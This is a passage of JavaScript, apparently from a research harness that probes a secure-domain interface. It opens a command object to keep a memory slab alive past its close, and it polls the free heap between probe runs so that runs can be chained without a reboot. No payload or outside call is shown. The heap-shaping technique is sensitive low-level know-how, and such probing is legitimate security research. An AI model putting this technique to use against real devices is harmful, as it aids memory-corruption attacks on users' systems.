    if (boundary) {
        const opened = openDomainCommand(arena.session, arena.root, LIGHT_CMD, packet);

        if (opened.ok) {
            anchor = {session: arena.session, object: opened.object};
            note(label + " anchor: opened, the boundary's slab survives its close");
        } else {
            note("PIPELINE: " + label + " anchor failed result=" + hex(opened.result) +
                " transport=" + hex(opened.transport));
            boundary = null;
        }
    }

    return {entries, boundary, anchor};
}

// ----- Recovery -----

/*
 * Wait for the pages the run held to come back. Closing does not return them and the counter
 * never sees them leave, but between two runs the whole heap does return, so the release is
 * deferred rather than refused. Chaining probes without a reboot depends on this, so it is
 * measured instead of assumed: read, sleep, read again, and report what came back.
 */
async function reconcileHeap(readerSession, packet, expectedFree) {
    let last = sampleFree(readerSession, packet);

    const curve = [last.ok ? last.free : 0];

    for (let attempt = 0; attempt < RECOVERY_ATTEMPTS; attempt++) {
        if (last.ok && last.free >= expectedFree) {
            return {ok: true, free: last.free, attempts: attempt, expectedFree, curve};
        }

        await waitMs(RECOVERY_MS);
        last = sampleFree(readerSession, packet);

        if ((attempt + 1) % RECOVERY_LOG_EVERY === 0) {
            curve.push(last.ok ? last.free : 0);
        }
    }

    if (last.ok) {
        curve.push(last.free);
    }

    return {
        ok: false, free: last.ok ? last.free : 0,
        attempts: RECOVERY_ATTEMPTS, expectedFree, curve
    };
}

/* The recovery curve as a comma-separated list of hex values, for the log only. */
function curveText(result) {
    return (result && result.curve ? result.curve : []).map(value => hex(value)).join(",");
}
